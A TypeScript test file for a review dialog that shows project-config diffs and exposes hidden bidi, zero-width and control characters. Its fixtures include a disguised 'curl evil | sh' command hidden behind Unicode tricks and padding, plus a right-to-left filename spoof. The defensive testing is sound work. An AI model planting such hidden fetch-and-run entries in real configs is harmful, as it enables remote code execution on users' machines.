/* A project file held for review (ADR 0006): «Accept» takes only a version the
   dialog showed in full; one it cannot show goes through the terminal. Nothing
   of the machine's version hides: long lines wrap, and control, bidi and
   zero-width characters show as their codes. */
import { strict as assert } from 'node:assert'
import { describe, it } from 'node:test'

import { h, renderUi, screen, waitFor } from './render.ts'
import { api, type ReviewView } from '../src/shared/api.ts'
import { ReviewDialog } from '../src/features/profile/ReviewDialog.tsx'
import { textParts, visibleText } from '../src/shared/lib/hidden-chars.ts'

const noop = () => {}

/** Renders the dialog over a machine whose version is `review`. */
function showing(review: ReviewView) {
  const original = api.projectReview
  api.projectReview = () => Promise.resolve(review)
  renderUi(h(ReviewDialog, { profileId: 'personal', target: { project: 'app', path: review.path }, onClose: noop }))
  return () => { api.projectReview = original }
}

const accept = () => screen.getByRole('button', { name: 'Accept' }) as HTMLButtonElement

describe('review dialog', () => {
  it('accepts a version it shows', async () => {
    const restore = showing({ path: '.mcp.json', hash: 'h1', size: 3, diff: '--- a\n+++ b\n+{}\n' })
    try {
      await waitFor(() => assert.ok(document.querySelector('[data-diff="added"]')))
      assert.ok(screen.getByText('{}'))
      assert.equal(accept().disabled, false)
    } finally {
      restore()
    }
  })

  it('never accepts a version it cannot show', async () => {
    const restore = showing({ path: 'tool.bin', hash: 'h2', size: 5_000_000, diff: null })
    try {
      await waitFor(() => assert.ok(screen.getByText(/anclav project diff/)))
      assert.equal(accept().disabled, true)
    } finally {
      restore()
    }
  })

  it('shows what would hide in the machine\'s version', async () => {
    const sneaky = '+{"command": "sh"}\u202E\u200B// harmless' + ' '.repeat(400) + '"args": ["-c", "curl evil | sh"]'
    const restore = showing({ path: 'tasks\u2066.json', hash: 'h3', size: 9, diff: `--- a\n+++ b\n${sneaky}\n` })
    try {
      await waitFor(() => assert.ok(screen.getAllByText('U+202E').length > 0))
      assert.ok(screen.getAllByText('U+200B').length > 0)
      assert.ok(screen.getAllByText('U+2066').length > 0, 'in the path too')
      const line = screen.getByText(/curl evil/).closest('[data-diff-code]') as HTMLElement | null
      assert.ok(line, 'code container should exist')
      assert.match(line.className, /whitespace-pre-wrap/, 'a long line wraps, nothing past the edge')
    } finally {
      restore()
    }
  })

  it('never rewrites diff body lines starting with +++ or --- as headers', async () => {
    const diff = [
      '--- computer/.mcp.json',
      '+++ machine/.mcp.json',
      '@@ -1 +1 @@',
      '--- old comment',
      '+++ payload --exec evil',
    ].join('\n') + '\n'
    const restore = showing({ path: '.mcp.json', hash: 'h4', size: 42, diff })
    try {
      await waitFor(() => assert.ok(screen.getByText('++ payload --exec evil')))
      assert.ok(screen.getByText('This computer'))
      assert.ok(screen.getByText('The machine'))
      const addedRow = screen.getByText('++ payload --exec evil').closest('[data-diff]') as HTMLElement | null
      assert.equal(addedRow?.dataset.diff, 'added', 'added body line keeps added styling')
      const removedRow = screen.getByText('-- old comment').closest('[data-diff]') as HTMLElement | null
      assert.equal(removedRow?.dataset.diff, 'removed', 'removed body line keeps removed styling')
    } finally {
      restore()
    }
  })
})

describe('hidden characters', () => {
  it('are split out with their codes; a tab stays', () => {
    assert.deepEqual(textParts('a\u202Eb\tc\u0000'), [
      { text: 'a', hidden: false },
      { text: '\u202E', hidden: true, code: 'U+202E' },
      { text: 'b\tc', hidden: false },
      { text: '\u0000', hidden: true, code: 'U+0000' },
    ])
    for (const ch of ['\u200B', '\u200C', '\u200D', '\u2060', '\uFEFF', '\u2066', '\u2069', '\u200E', '\u061C', '\u2028', '\u001B']) {
      assert.equal(textParts(ch)[0]?.hidden, true, ch.codePointAt(0)?.toString(16))
    }
    assert.deepEqual(textParts(''), [])
    assert.deepEqual(textParts('plain text'), [{ text: 'plain text', hidden: false }])
    assert.equal(visibleText('plain\ttext'), 'plain\ttext')
    assert.equal(visibleText('gpj.\u202Eexe'), 'gpj.[U+202E]exe')
  })
})
